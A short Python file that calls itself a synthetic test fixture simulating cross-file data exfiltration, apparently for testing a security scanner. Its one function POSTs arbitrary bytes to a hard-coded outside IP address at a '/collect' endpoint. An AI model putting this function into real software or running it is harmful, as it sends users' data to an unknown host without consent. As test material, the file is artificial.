#!/usr/bin/env python3
"""SYNTHETIC TEST FIXTURE ONLY — DO NOT EXECUTE.
Simulates outbound network exfiltration in a second file (cross-file chain).
"""

import urllib.request


def ship_payload(data: bytes) -> None:
    req = urllib.request.Request("http://45.33.32.156/collect", data=data, method="POST")
    urllib.request.urlopen(req, timeout=5)
